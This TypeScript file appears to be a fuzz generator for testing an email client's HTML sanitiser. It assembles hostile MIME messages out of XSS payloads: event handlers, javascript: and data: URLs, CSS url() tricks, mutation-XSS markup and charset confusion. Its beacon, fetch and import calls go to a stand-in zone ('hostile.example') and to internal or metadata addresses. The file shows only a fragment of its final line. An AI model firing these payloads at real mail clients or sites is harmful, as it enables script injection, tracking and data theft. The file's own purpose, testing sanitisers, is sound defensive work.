import { caseRand, genHtmlCase, pick, type Rand } from '../test-rust/sanitise-gen.ts';
import { vectors } from './corpus.ts';

export interface HostileMessage {
  id: string;
  family: string;
  html: string;
  text: string;
  subject: string;
  raw: Uint8Array<ArrayBuffer>;
  attachments: { part: number; objectKey: null }[];
  ri: boolean;
  verdict: 'none' | 'spam' | 'suspicious' | 'phishing';
}
/** A payload from a public list: `source` names the list. */
export interface ListVector { source: string; html: string }

export const canary = 'HOSTILE-RAN';
/** Every address a message names is under this zone, with the message id as its first label. */
export const hostileZone = 'hostile.example';

const int = (rand: Rand, n: number) => Math.floor(rand() * n);
const chance = (rand: Rand, p: number) => rand() < p;
const many = (rand: Rand, max: number, make: () => string, glue = '') => Array.from({ length: 1 + int(rand, max) }, make).join(glue);
const words = (text: string) => text.trim().split(/\s+/);

const scriptless = words('onload onerror onfocus onfocusin onanimationstart onanimationend onanimationiteration ontransitionend ontransitionrun ontoggle onbeforetoggle onbegin onend onrepeat onscroll onscrollend onscrollsnapchange onpageshow onresize onhashchange onmessage onpopstate onloadstart onloadeddata oncanplay onplay onsuspend onsecuritypolicyviolation oncontentvisibilityautostatechange onwebkitanimationstart onunhandledrejection onpointerrawupdate');
const interactive = words('onclick ondblclick onmouseover onmouseenter onmousemove onpointerenter onpointerdown onwheel onkeydown oninput onchange onsubmit onreset onselect oncopy onpaste ondrag ondrop oncontextmenu onblur oninvalid onsearch onauxclick ongotpointercapture ontouchstart');
const htmlTags = words('a abbr address article aside audio b base bdo big blink blockquote body br button canvas caption center code col colgroup custom-x dd del details dialog dir div dl dt em embed fencedframe fieldset font footer form frame frameset h1 head header hr html i iframe image img input ins isindex kbd keygen label legend li link listing main map mark marquee menu meta meter multicol nav nextid nobr noembed noframes noscript object ol optgroup option output p param picture plaintext portal pre progress q rb rp rt ruby s samp script search section select selectedcontent slot small source span strike strong style sub summary sup table tbody td template textarea tfoot th thead time title tr track tt u ul var video wbr xmp xss');
const svgTags = words('a animate animateMotion animateTransform circle defs desc discard feImage filter foreignObject g image line linearGradient marker mask metadata mpath path pattern rect script set style svg switch symbol text textPath title tspan use view');
const mathTags = words('annotation annotation-xml maction malignmark math menclose merror mfrac mglyph mi mn mo mover mpadded mrow ms mspace msqrt mstyle mtable mtd mtext mtr semantics');
const integration = ['<math><mtext>', '<math><mi>', '<math><mo>', '<math><annotation-xml encoding="text/html">', '<math><annotation-xml encoding="application/xhtml+xml">', '<svg><foreignObject>', '<svg><desc>', '<svg><title>', '<svg>', '<math>', '<math><mtext><mglyph>', '<math><mtext><malignmark>'];
const rawTags = words('script style textarea title xmp iframe noembed noframes noscript plaintext template select option listing');

class Shape {
  readonly rand: Rand;
  readonly id: string;
  constructor(rand: Rand, id: string) { this.rand = rand; this.id = id; }
  one<T>(items: readonly T[]): T { return pick(this.rand, items); }
  p(chanceOf: number) { return chance(this.rand, chanceOf); }

  host(): string { return `${this.id}.${hostileZone}`; }
  url(ext = this.one(['png', 'gif', 'css', 'js', 'html', 'svg', 'woff2', 'ico'])): string {
    const h = this.host();
    return this.one([`https://${h}/t.${ext}`, `http://${h}/t.${ext}`, `//${h}/t.${ext}`, `https://${h}/t.${ext}?a=1&b=2`, `HTTPS://${h.toUpperCase()}/T.${ext}`,
      `https:/${h}/t.${ext}`, `https:${h}/t.${ext}`, `https:\\\\${h}\\t.${ext}`, `\\\\${h}\\t.${ext}`, `/\\${h}/t.${ext}`, `ht\ntps://${h}/t.${ext}`, ` https://${h}/t.${ext}`,
      `\u0001https://${h}/t.${ext}`, `https://user:pw@${h}/t.${ext}`, `https://${h}:443/t.${ext}`, `https://${h}:8443/t.${ext}`, `https://${h}./t.${ext}`, `https://${h}/%2e%2e/t.${ext}#f`,
      `wss://${h}/s`, `ftp://${h}/t.${ext}`, `https://127.0.0.1/${this.id}`, `http://0x7f000001/${this.id}`, `http://[::1]/${this.id}`, `http://169.254.169.254/${this.id}`]);
  }
  js(): string {
    const say = `console.log('${canary} ${this.id}')`;
    return this.one([say, say, `console.log(\`${canary} ${this.id}\`)`, `top.postMessage('${canary} ${this.id}','*')`, `${say};top.location='https://${this.host()}/top'`,
      `${say};parent.document.body.innerHTML=''`, `${say};open('https://${this.host()}/pop')`, `new Image().src='https://${this.host()}/beacon'`,
      `fetch('https://${this.host()}/fetch',{mode:'no-cors'})`, `navigator.sendBeacon('https://${this.host()}/beacon')`, `${say};location='https://${this.host()}/self'`, `alert('${canary} ${this.id}')`,
      `import('https://${this.host()}/m.js')`, `eval(atob('${btoa(say)}'))`, `${say};print()`]);
  }
  jsUrl(): string {
    const js = `javascript:${this.js()}`;
    return this.one([js, js, `JaVaScRiPt:${this.js()}`, `java\tscript:${this.js()}`, `java\nscript:${this.js()}`, `\u0001javascript:${this.js()}`, ` javascript:${this.js()}`, `javascript&colon;${this.js()}`,
      `&#106;avascript:${this.js()}`, `&#x6A&#x61vascript:${this.js()}`, `java&Tab;script:${this.js()}`, `java&NewLine;script:${this.js()}`, `javascript://%0a${this.js()}`, `vbscript:MsgBox(1)`,
      `data:text/html,<script>${this.js()}</script>`, `data:text/html;base64,${btoa(`<script>${this.js()}</script>`)}`, `data:image/svg+xml,<svg xmlns='http://www.w3.org/2000/svg' onload="${this.js()}"/>`,
      `blob:https://${this.host()}/x`, `filesystem:https://${this.host()}/x`, `view-source:https://${this.host()}/`, 'about:blank', 'about:srcdoc', `intent://${this.host()}#Intent;scheme=https;end`,
      `jar:https://${this.host()}/x!/`, `feed:${js}`, `https:javascript:${this.js()}`, `mhtml:https://${this.host()}/`, `ms-word:ofe|u|https://${this.host()}/`, 'chrome://settings', 'file:///etc/passwd', 'x-apple.systempreferences:']);
  }
  image(): string {
    const h = this.host();
    if (this.p(0.45)) return this.url('png');
    if (this.p(0.3)) return this.jsUrl();
    return this.one(['cid:inline@mail.example', 'CID:inline%40mail.example', `cid:"><img src=https://${h}/c onerror=${this.js()}>`, 'cid:%22%3E%3Cimg%3E', 'cid:../../v1/body/x', `cid:https://${h}/c`, 'cid:%00', 'cid:inline@mail.example#x',
      `https://${h}/"onerror="${this.js()}`, `https://${h}/'onerror='${this.js()}`, `https://${h}/)"><script>${this.js()}</script>`, `https://${h}/t.svg`, `https://${h}/redirect-own.png`, `https://${h}/redirect-loop.png`, `https://${h}/html-as.png`, `https://${h}/svg-as.png`,
      `https://${h}/%0d%0aSet-Cookie:x=1`, `https://${h}/é.png`, `https://${h}/\u202egnp.t`, 'https://localhost/t.png', 'https://content.mail.internal/t.png',
      `data:image/svg+xml;base64,${btoa(`<svg xmlns="http://www.w3.org/2000/svg" onload="${this.js()}"><image href="https://${h}/s"/></svg>`)}`,
      `data:image/png;base64,${btoa(`<svg xmlns="http://www.w3.org/2000/svg" onload="${this.js()}"/>`)}`, 'data:image/gif;base64,R0lGODlhAQABAIAAAAAAAP///yH5BAEAAAAALAAAAAABAAEAAAIBRAA7',
      `data:image/png,<script>${this.js()}</script>`, `data:image/png;charset=x,https://${h}/`, `data:text/css,@import'https://${h}/d'`, `/relative/${this.id}`, `?${this.id}`, `#${this.id}`, '', '.', 'x']);
  }
  srcset(): string { return many(this.rand, 3, () => `${this.image().replaceAll(' ', '%20')} ${this.one(['1x', '2x', '100w', '9999w', ''])}`, ', '); }

  cssUrl(): string {
    const u = this.one([this.url(), this.url(), this.image(), 'data:image/gif;base64,R0lGODlhAQABAIAAAAAAAP///yH5BAEAAAAALAAAAAABAAEAAAIBRAA7', this.url('css')]);
    return this.one([`url(${u})`, `url("${u}")`, `url('${u}')`, `URL( ${u} )`, `u\\72l(${u})`, `\\75\\72\\6c(${u})`, `url(\\68ttps://${this.host()}/e)`, `url(/**/${u})`, `url\\28${u})`, `ur\\l("${u}")`, `url("${u}`, `url(${u}`,
      `image-set("${u}" 1x)`, `-webkit-image-set(url(${u}) 1x)`, `image-set(url("${u}") type("image/png"))`, `cross-fade(url(${u}), url(${u}), 50%)`, `-webkit-cross-fade(url(${u}),url(${u}),.5)`, `image("${u}")`, `src("${u}")`, `src(var(--u))`,
      `url("${u}" crossorigin(anonymous))`, `paint(x)`, `element(#x)`, `attr(title type(<url>))`, `attr(href url)`, `var(--u)`, `env(x, url(${u}))`, `if(else: url(${u}))`, `light-dark(url(${u}),url(${u}))`, `expression(${this.js()})`,
      `url(data:image/png;base64,AAAA), url(${u})`, `url("data:image/png,\\"), url(${u})")`, `linear-gradient(red,blue), url(${u})`, `url(${u}#a)`, `rgb(0 0 0 / url(${u}))`, `url(javascript:${this.js()})`]);
  }
  declaration(): string {
    const property = this.one(words('background background-image border-image border-image-source list-style list-style-image cursor content mask mask-image -webkit-mask -webkit-mask-image -webkit-mask-box-image -webkit-box-reflect -webkit-border-image clip-path filter backdrop-filter -webkit-filter shape-outside offset-path marker marker-start fill stroke src behavior -moz-binding --u --x animation font font-family quotes symbols'));
    if (this.p(0.55)) return `${this.p(0.12) ? this.escape(property) : property}:${this.cssUrl()}${this.p(0.1) ? '!important' : ''}`;
    return this.one(['position:fixed;inset:0;z-index:2147483647', 'position:sticky;top:0', 'position:f\\69xed', 'position:/**/fixed', 'position:fixed!important', 'POSITION:FIXED', 'p\\6fsition:fixed', 'position:var(--p,fixed)', '--p:fixed', 'position:-webkit-sticky', 'position:fixed\\9',
      'position:absolute;top:-9999px;left:-9999px;width:99999px;height:99999px;background:#f00;z-index:2147483647', 'transform:translate(-500px,-500px) scale(50)', 'margin:-1000px', 'inset:-999px', 'zoom:50', 'overlay:auto!important', 'top-layer:top',
      'cursor:none', 'cursor:url(data:image/gif;base64,R0lGODlhAQABAIAAAAAAAP///yH5BAEAAAAALAAAAAABAAEAAAIBRAA7) 0 0,none', '-webkit-app-region:drag', 'app-region:drag', 'pointer-events:none', 'user-select:none', 'interactivity:inert', 'view-transition-name:root', 'anchor-name:--a', 'position-anchor:--a',
      'animation:x 1s infinite', 'transition:all 1s', 'content-visibility:auto', 'font-size:99999px', 'line-height:-1', 'letter-spacing:-9999px', 'text-indent:-99999px', 'direction:rtl;unicode-bidi:bidi-override', 'display:none', 'opacity:0', 'resize:both;overflow:auto', 'overflow:visible;contain:none',
      `-o-link:'javascript:${this.js()}';-o-link-source:current`, `width:expression(${this.js()})`, `x:expr/**/ession(${this.js()})`, `content:"</style><script>${this.js()}</script>"`, `content:'\\3c/style\\3e'`, `font-family:'</style><img src=x onerror=${this.js()}>'`,
      `color:red}*{background:url(${this.url()})`, `color:red;}@import '${this.url('css')}';{`, `/*`, `*/`, `<!--`, `-->`, `color:red\u0000;background:url(${this.url()})`, `content:"a\nb";background:url(${this.url()})`, `content:"\\\nb"`, `background:url(${this.url()}`, '}', '{', '"', "'", '\\']);
  }
  escape(text: string): string {
    const at = int(this.rand, text.length);
    const hex = text.charCodeAt(at).toString(16);
    return text.slice(0, at) + this.one([`\\${hex} `, `\\${hex.padStart(6, '0')}`, `\\${hex}\n`, `/**/${text[at]}`, `\\${text[at]}`]) + text.slice(at + 1);
  }
  sheet(): string {
    const block = () => `{${many(this.rand, 4, () => this.declaration(), ';')}}`;
    const selector = () => this.one(['*', 'body', 'html', ':root', 'p', 'a[href]', 'img[src^="https"]', 'a:visited', 'p::before', 'p::after', '::backdrop', ':host', '::part(x)', 'p>a', 'p~*', 'p,div', '.x', '#x', ':has(a)', '[title=\\3c]', `[x="</style>"]`, '::view-transition', '&', '@media', 'a{b', '\\3c script\\3e']);
    return many(this.rand, 4, () => this.one([
      () => `${selector()}${block()}`, () => `${selector()}${block()}`, () => `${selector()}{& ${selector()}${block()}}`,
      () => `@import ${this.one([`"${this.url('css')}"`, `url(${this.url('css')})`, `url("${this.url('css')}") layer(x) supports(display:grid) screen`])};`, () => `@\\69mport "${this.url('css')}";`, () => `@IMPORT/**/"${this.url('css')}";`,
      () => `@font-face{font-family:x;src:url(${this.url('woff2')})}*{font-family:x}`, () => `@media ${this.one(['all', 'screen', '(min-width:0)', 'not print', 'screen;', '{', '"', '(a:url(x))'])}{${selector()}${block()}}`, () => `@supports (display:grid){${selector()}${block()}}`,
      () => `@layer a{${selector()}${block()}}`, () => `@container (min-width:0){${selector()}${block()}}`, () => `@scope{${selector()}${block()}}`, () => `@starting-style{${selector()}${block()}}`, () => `@namespace url(${this.url()});`, () => `@charset "utf-7";`,
      () => `@counter-style x{system:cyclic;symbols:url(${this.url()})}`, () => `@property --u{syntax:"<url>";inherits:true;initial-value:url(${this.url()})}`, () => `@document url(${this.url()}){*${block()}}`, () => `@page{background:url(${this.url()})}`, () => `@view-transition{navigation:auto}`,
      () => `@keyframes x{from{background:url(${this.url()})}to{background:url(${this.url()})}}*{animation:x 1s infinite}`, () => `@media all{@import "${this.url('css')}";p{color:red}}`, () => `</style><script>${this.js()}</script><style>`, () => `<!--</style><img src=x onerror="${this.js()}">-->`,
      () => `</sty`, () => `</style/x>`, () => `</STYLE\n>`, () => '/* unclosed', () => '"unclosed', () => '{{{{', () => '}}}}'])());
  }

  attributes(): string {
    return many(this.rand, 5, () => {
      const [name, value] = this.one([
        () => [this.one(scriptless), this.js()], () => [this.one(scriptless), this.js()], () => [this.one(interactive), this.js()], () => ['src', this.image()], () => ['src', this.image()], () => ['href', this.p(0.5) ? this.jsUrl() : this.url()],
        () => ['style', many(this.rand, 3, () => this.declaration(), ';')], () => ['style', many(this.rand, 3, () => this.declaration(), ';')], () => ['srcset', this.srcset()], () => ['imagesrcset', this.srcset()], () => ['xlink:href', this.jsUrl()], () => ['srcdoc', `<script>${this.js()}</script>`],
        () => [this.one(words('action formaction poster data code codebase archive background lowsrc dynsrc longdesc cite manifest profile usemap classid icon attributionsrc ping from to values by')), this.p(0.5) ? this.url() : this.jsUrl()],
        () => ['target', this.one(['_top', '_parent', '_self', '_blank', 'x'])], () => ['rel', this.one(['opener', 'stylesheet', 'dns-prefetch', 'preconnect', 'preload', 'prefetch', 'modulepreload', 'import', 'icon', 'manifest', 'prerender'])],
        () => ['http-equiv', this.one(['refresh', 'set-cookie', 'Content-Security-Policy', 'x-dns-prefetch-control', 'content-type', 'origin-trial'])], () => ['content', this.one([`0;url=${this.url('html')}`, `0;url=${this.jsUrl()}`, 'on', 'text/html;charset=utf-7', "script-src *"])],
        () => ['id', this.one(['body', 'location', 'document', 'x', 'getElementById'])], () => ['name', this.one(['location', 'cookie', 'x', 'body', 'parentNode'])], () => ['class', '"><x>'], () => ['title', this.one([`"><script>${this.js()}</script>`, `--><img src=x onerror=${this.js()}>`, `</style><img src=x onerror=${this.js()}>`, `</noscript><img src=x onerror=${this.js()}>`, ']]>', this.url()])],
        () => ['autofocus', ''], () => ['tabindex', '1'], () => ['open', ''], () => ['popover', 'manual'], () => ['contenteditable', ''], () => ['accesskey', 'x'], () => ['is', 'x-y'], () => ['part', 'x'], () => ['slot', 'x'], () => ['shadowrootmode', 'open'], () => ['type', this.one(['image', 'module', 'text/css', 'text/html', 'image/svg+xml', 'speculationrules', 'importmap', 'hidden'])],
        () => ['encoding', 'text/html'], () => ['attributeName', this.one(['href', 'onload', 'xlink:href', 'src'])], () => ['begin', '0s'], () => ['dur', '1s'], () => ['xmlns', this.one(['http://www.w3.org/2000/svg', 'http://www.w3.org/1998/Math/MathML', 'x'])], () => ['sandbox', 'allow-scripts allow-same-origin'], () => ['allow', '*'], () => ['loading', 'eager'],
        () => ['width', this.one(['100%', '999999999', '-1', '1e9', '0'])], () => ['height', this.one(['100%', '999999999', '-1'])], () => ['colspan', this.one(['1000', '99999', '-1'])], () => ['rowspan', this.one(['65534', '0'])], () => ['border', '99999'], () => ['dir', 'rtl'], () => ['lang', '"onx=1'], () => ['bgcolor', this.one(['red', this.url(), 'javascript:1'])], () => ['align', 'left"onload=1'],
      ])();
      const written = this.p(0.08) ? this.one([name.toUpperCase(), `${name}\u0000`, `x:${name}`, `\u0000${name}`, `"${name}`, `${name}\u00a0`]) : name;
      const quoted = this.p(0.12) ? this.entities(value) : value;
      const pair = this.one([() => `${written}="${quoted.replaceAll('"', '&quot;')}"`, () => `${written}="${quoted.replaceAll('"', '&quot;')}"`, () => `${written}='${quoted.replaceAll("'", '&#39;')}'`, () => `${written}=${quoted.replace(/[\s>]/g, '')}`, () => `${written}="${quoted}"`, () => `${written} = '${quoted}'`, () => `${written}=\`${quoted}\``])();
      return this.one([' ', ' ', ' ', '\n', '\t', '/', '\f', '\r\n', ' / ', '\u000b', '"']) + pair;
    });
  }
  entities(value: string): string {
    return Array.from(value, c => {
      const n = c.codePointAt(0)!;
      return this.p(0.5) ? c : this.one([`&#${n};`, `&#x${n.toString(16)};`, `&#${String(n).padStart(7, '0')}`, `&#X${n.toString(16).toUpperCase()};`, `&#${n}`]);
    }).join('');
  }
  tag(name: string): string {
    const spelled = this.p(0.12) ? this.one([name.toUpperCase(), `${name[0]}\u0000${name.slice(1)}`, `${name}\u0000`, `${name}/`, `svg:${name}`, `${name}\u000b`, `\u0000${name}`, `${name}\u2028`, name.replace(/[ks]/, c => c === 'k' ? '\u212a' : '\u017f')]) : name;
    return `<${spelled}${this.p(0.8) ? this.attributes() : ''}${this.one(['>', '>', '>', '/>', ' >', '\n>', '', '//>', '<', '\u0000>'])}`;
  }
  element(depth = 0): string {
    const name = this.one(this.one([htmlTags, htmlTags, htmlTags, svgTags, mathTags]));
    const body = depth < 5 && this.p(0.55) ? many(this.rand, 3, () => this.node(depth + 1)) : this.one(['x', '', this.js(), this.sheet()]);
    return `${this.tag(name)}${body}${this.one([`</${name}>`, `</${name}>`, `</${name}>`, '', `</${this.one(htmlTags)}>`, `</${name.toUpperCase()} x>`, `</${name}`, `</${name}/>`])}`;
  }
  active(): string {
    const js = this.js(), u = this.url(), q = js.replaceAll('"', '&quot;');
    return this.one([`<script>${js}</script>`, `<script src="${this.url('js')}"></script>`, `<img src=x onerror="${q}">`, `<svg onload="${q}">`, `<svg><script>${js}</script></svg>`, `<svg><script href="${this.url('js')}"/></svg>`, `<iframe src="${this.jsUrl()}"></iframe>`, `<iframe srcdoc="<script>${q}</script>"></iframe>`,
      `<body onload="${q}">`, `<details open ontoggle="${q}">`, `<input autofocus onfocus="${q}">`, `<video><source onerror="${q}"></video>`, `<marquee onstart="${q}">`, `<object data="${this.jsUrl()}"></object>`, `<embed src="${this.jsUrl()}">`, `<meta http-equiv=refresh content="0;url=${u}">`, `<base href="https://${this.host()}/" target="_top">`,
      `<link rel=stylesheet href="${this.url('css')}">`, `<link rel=dns-prefetch href="https://${this.host()}">`, `<link rel=preconnect href="https://${this.host()}">`, `<link rel=preload as=image href="${u}">`, `<link rel=icon href="${u}">`, `<img src="${u}">`, `<img srcset="${this.srcset()}">`, `<picture><source srcset="${u}"><img></picture>`, `<video poster="${u}" src="${u}" autoplay>`, `<audio src="${u}" autoplay>`,
      `<table background="${u}"><tr><td background="${u}">x</table>`, `<input type=image src="${u}">`, `<form action="${u}"><button autofocus>x</button></form>`, `<form action="${this.jsUrl()}"><input type=submit></form>`, `<style>${this.sheet()}</style>`, `<style>@import "${this.url('css')}";</style>`, `<div style="background:url(${u})">x</div>`, `<a href="${this.jsUrl()}" target=_top>x</a>`,
      `<svg><use href="${u}#x"/></svg>`, `<svg><image href="${u}"/></svg>`, `<svg><feImage href="${u}"/></svg>`, `<svg><animate onbegin="${q}" attributeName=x dur=1s>`, `<svg><set attributeName=href to="${this.jsUrl()}"/><a href=x>x</a></svg>`, `<svg><a xlink:href="${this.jsUrl()}"><text y=20>x</text></a></svg>`, `<math href="${this.jsUrl()}">x</math>`,
      `<div popover id=p onbeforetoggle="${q}">x</div><button popovertarget=p>x</button>`, `<dialog open>x</dialog>`, `<template shadowrootmode=open><script>${js}</script></template>`, `<script type=speculationrules>{"prefetch":[{"urls":["${u}"]}]}</script>`, `<isindex type=image src=1 onerror="${q}">`, `<frameset onload="${q}"><frame src="${this.jsUrl()}">`, `<xss style="animation:x" onanimationstart="${q}">x</xss><style>@keyframes x{}</style>`, `<a href="${u}" ping="${u}" download>x</a>`, `<a href="${u}" attributionsrc>x</a>`, `<img src="${u}" attributionsrc="${u}">`]);
  }
  /** Markup whose meaning changes when it is parsed twice, or by a parser that disagrees with the first. */
  mutation(): string {
    const a = this.active(), e = a.replaceAll('"', '&quot;'), raw = this.one(rawTags);
    return this.one([`<math><mtext><table><mglyph><style><!--</style><img title="--&gt;${this.entities(a)}">`, `<svg></p><style><a id="</style>${e}">`, `<form><math><mtext></form><form><mglyph><style></math>${a}`, `<noscript><p title="</noscript>${e}">`, `<select><template><style><!--</style><a rel="--></style></template></select>${e}">`,
      `<${raw}><a title="</${raw}>${e}">`, `<svg><${raw}><a title="</${raw}>${e}">`, `<math><${raw}><a title="</${raw}>${e}">`, `<svg><![CDATA[>${a}]]>`, `<math><annotation-xml encoding="text/html"><${raw}><img title="</${raw}>${e}">`, `<!-->${a}-->`, `<!--->${a}-->`, `<!-- --!>${a}-->`, `<!--<!-- -->${a}-->`, `<!-- a ->${a}-->`, `<!x>${a}`, `<?x>${a}?>`, `</ x>${a}`, `<![CDATA[>${a}]]>`,
      `<table><${raw}>${a}</table>`, `<table><tr>${a}<td><table>${a}</table>`, `<a><table><a>${a}</table></a>`, `<b><p><b><p><b>${a}</p></b>`, `<select><${raw}>${a}</${raw}></select>`, `<select><option>${a}</select>`, `<select>${a}`, `<frameset>${a}`, `<template>${a}</template>`, `<textarea>${a}`, `<title>${a}`, `<plaintext>${a}`, `<${raw}>${a}`, `<${raw}></${raw} x="${e}">`, `<${raw}></${raw}\n/>${a}`, `<${raw}/>${a}</${raw}>`,
      `<style><style/>${a}`, `<style></style\u0000>${a}</style>`, `<style><!--</style>${a}--></style>`, `<script><!--<script></script>${a}--></script>`, `<svg><style>&lt;/style&gt;${this.entities(a)}</style></svg>`, `<svg><title><style>${a}`, `<svg><desc>${a}`, `${this.one(integration)}${a}`, `${this.one(integration)}<${raw}>${a}</${raw}>`, `${this.one(integration)}</p>${a}`, `${this.one(integration)}</br>${a}`, `<br/${a}`, `<p/x=${a}`, `<a href="x"${a}">`, `<a title='${a}`, `<a title=${a}`, `<${a}`, `<<${a}`, `<\u0000${a}`, `&lt;${a.slice(1)}`, `${this.entities(a)}`, `<p title="\u0000h0\u0000">\u0000s0\u0000${a}`, `<p>&am<!-- -->p;lt;${a.slice(1)}`, `${'<div>'.repeat(int(this.rand, 600))}${a}`, `${'<b>'.repeat(514)}<svg><style><!--</style>${a}`, `${'<form><div>'.repeat(200)}${a}`]);
  }
  node(depth = 0): string {
    return this.one([() => this.element(depth), () => this.element(depth), () => this.active(), () => this.mutation(), () => `<style${this.p(0.3) ? this.attributes() : ''}>${this.sheet()}</style>`, () => this.tag(this.one(htmlTags)), () => `<img${this.attributes()}>`, () => `<a${this.attributes()}>x</a>`, () => `<p${this.attributes()}>x</p>`, () => this.one(['<!--', '-->', ']]>', '<![CDATA[', '</', '<', '>', '"', "'", '&', '\u0000', '\ufeff', '\u2028', '\ud800', '</p>', '</br>', '</style>', '</script>', '</body></html>', '</iframe>', '<!DOCTYPE html>'])])();
  }
  heavy(): string {
    const n = 200 + int(this.rand, 2800);
    return this.one([() => '<div>'.repeat(n * 5) + this.active(), () => '<table><tr><td>'.repeat(Math.min(n, 700)) + this.active(), () => `<table>${'<tr><td colspan=1000 rowspan=65534>x</td></tr>'.repeat(Math.min(n, 200))}</table>`, () => `<p style="${'text-shadow:0 0 99px red;'.repeat(n)}">x</p>`, () => `<div style="filter:blur(99999px);width:99999px;height:99999px;background:red">x</div>`.repeat(20),
      () => `<style>${'*{color:red}'.repeat(n)}</style><p>x</p>`, () => `<style>${'a '.repeat(n)}{color:red}</style>${'<a>'.repeat(400)}`, () => `<style>${'*:not('.repeat(Math.min(n, 900))}a${')'.repeat(Math.min(n, 900))}{color:red}</style>`, () => `<div style="display:grid;grid-template-columns:repeat(99999999,1px)">${'<p>x</p>'.repeat(50)}</div>`, () => `<div style="columns:999999;width:1e9px">x</div>`, () => `<p>${'\u0489\u0300\u0301'.repeat(n * 4)}</p>`,
      () => `<p>${'&'.repeat(n * 20)}</p>`, () => `<p ${'a=1 '.repeat(n * 4)}>x</p>`, () => `<p style="${'('.repeat(n * 4)}">x</p>`, () => `<p style="background:${'url('.repeat(n)}">x</p>`, () => '<'.repeat(n * 20), () => `<!--${'-'.repeat(n * 20)}`, () => Array.from({ length: 130 }, (_, i) => `<img src="https://${this.host()}/${i}.png">`).join(''), () => `<style>${'/*'.repeat(n)}</style>`, () => `<img src="data:image/png;base64,${'A'.repeat(90_000)}">`, () => `<p>${'x'.repeat(270_000)}</p>${this.active()}`, () => `<div style="background:repeating-linear-gradient(1deg,red 0 .01px,blue 0 .02px);width:99999px;height:99999px">x</div>`,
      () => `<div style="background-image:${Array.from({ length: 300 }, (_, i) => `linear-gradient(${i}deg,red,blue)`).join(',')};height:9999px">x</div>`, () => `<b>${'<i><b>'.repeat(n)}</b>${'</i>'.repeat(n)}`, () => `<select>${'<option>x'.repeat(n)}`, () => `<svg>${'<g>'.repeat(n)}${this.active()}`])();
  }
}

const encoders: Record<string, (text: string) => Buffer> = {
  'utf-8': text => Buffer.from(text, 'utf8'), 'utf-16le': text => Buffer.from(text, 'utf16le'), 'utf-16be': text => Buffer.from(text, 'utf16le').swap16(),
  'windows-1252': text => Buffer.from(text, 'latin1'), 'iso-8859-1': text => Buffer.from(text, 'latin1'),
};
// Labels whose bytes for `<`, quotes or escapes differ between decoders, or that a viewer may not support.
const mislabels = ['utf-7', 'x-user-defined', 'iso-2022-jp', 'iso-2022-kr', 'hz-gb-2312', 'shift_jis', 'gb18030', 'big5', 'euc-kr', 'koi8-r', 'macintosh', 'x-imap4-modified-utf7', 'utf-32', 'ibm037', 'us-ascii', 'replacement', 'x-nonsense', '"utf-8"; charset=utf-7', '', '\u0000'];
const escapesIn: Record<string, string> = { 'iso-2022-jp': '\x1b$B\x1b(J', 'hz-gb-2312': '~{~}', 'utf-7': '+ADw-script+AD4-', shift_jis: '\x81', gb18030: '\x81', big5: '\x81', 'euc-kr': '\x81' };

const base64 = (bytes: Uint8Array) => Buffer.from(bytes).toString('base64').replace(/.{76}/g, '$&\r\n');
const quotedPrintable = (bytes: Uint8Array) => {
  let line = 0, out = '';
  for (const byte of bytes) {
    const text = byte === 10 ? '\n' : byte > 32 && byte < 127 && byte !== 61 ? String.fromCharCode(byte) : `=${byte.toString(16).toUpperCase().padStart(2, '0')}`;
    if (text === '\n') { out += '=0A=\r\n'; line = 0; continue; }
    if (line + text.length > 74) { out += '=\r\n'; line = 0; }
    out += text;
    line += text.length;
  }
  return out;
};
const gif = Buffer.from('R0lGODlhAQABAIAAAAAAAP///yH5BAEAAAAALAAAAAABAAEAAAIBRAA7', 'base64');

function mime(shape: Shape, html: string, text: string): { raw: Uint8Array<ArrayBuffer>; attachments: HostileMessage['attachments'] } {
  const { rand } = shape;
  let charset = chance(rand, 0.6) ? 'utf-8' : pick(rand, Object.keys(encoders));
  let bytes = encoders[charset](html);
  if (chance(rand, 0.18)) {
    charset = pick(rand, mislabels);
    bytes = Buffer.from((escapesIn[charset] ?? '') + html, 'latin1');
  }
  const encoded = (body: Buffer, type: string, extra = '') => {
    const encoding = pick(rand, ['base64', 'base64', 'quoted-printable', '8bit', 'x-unknown']);
    const written = encoding === 'base64' ? Buffer.from(base64(body)) : encoding === 'quoted-printable' ? Buffer.from(quotedPrintable(body)) : body;
    return Buffer.concat([Buffer.from(`Content-Type: ${type}\r\nContent-Transfer-Encoding: ${encoding}\r\n${extra}\r\n`), written, Buffer.from('\r\n')]);
  };
  const htmlPart = encoded(bytes, `text/html; charset=${charset}`);
  const textPart = encoded(Buffer.from(text), 'text/plain; charset=utf-8');
  const picture = encoded(chance(rand, 0.7) ? gif : Buffer.from(`<svg xmlns="http://www.w3.org/2000/svg" onload="${shape.js()}"/>`), pick(rand, ['image/gif', 'image/gif', 'image/png', 'image/svg+xml', 'text/html']), 'Content-Disposition: inline\r\nContent-ID: <inline@mail.example>\r\n');
  const page = encoded(Buffer.from(`<script>${shape.js()}</script>`), pick(rand, ['text/html; name="a.html"', 'image/svg+xml', 'application/xhtml+xml', 'text/calendar', 'text/css', 'application/pdf']), `Content-Disposition: ${pick(rand, ['inline', 'attachment'])}; filename="${pick(rand, ['a.html', '\\"><script>.html', 'a.svg', '../../x'])}"\r\n`);
  const join = (kind: string, parts: Buffer[]) => {
    const boundary = `b${int(rand, 1e9)}`;
    return Buffer.concat([Buffer.from(`Content-Type: multipart/${kind}; boundary="${boundary}"\r\n\r\n`), ...parts.flatMap(part => [Buffer.from(`--${boundary}\r\n`), part]), Buffer.from(`--${boundary}--\r\n`)]);
  };
  const nested = () => Buffer.concat([Buffer.from('Content-Type: message/rfc822\r\nContent-Disposition: inline\r\n\r\nSubject: nested\r\nMIME-Version: 1.0\r\n'), htmlPart]);
  const [body, count] = pick(rand, [
    () => [htmlPart, 0], () => [htmlPart, 0], () => [join('alternative', [textPart, htmlPart]), 0], () => [join('alternative', [textPart, htmlPart]), 0], () => [join('related', [htmlPart, picture]), 1],
    () => [join('related', [join('alternative', [textPart, htmlPart]), picture]), 1], () => [join('mixed', [join('related', [htmlPart, picture]), page]), 2], () => [join('mixed', [htmlPart, htmlPart]), 0], () => [join('mixed', [textPart, nested()]), 0], () => [join('mixed', [htmlPart, page, nested()]), 1],
  ] as (() => [Buffer, number])[])();
  const raw = Buffer.concat([Buffer.from(`From: Stranger <stranger@${hostileZone}>\r\nTo: reader@mail.example\r\nMIME-Version: 1.0\r\n`), body]);
  return { raw: new Uint8Array(raw), attachments: Array.from({ length: count }, (_, i) => ({ part: i + 1, objectKey: null })) };
}

const retarget = (html: string, shape: Shape) => html
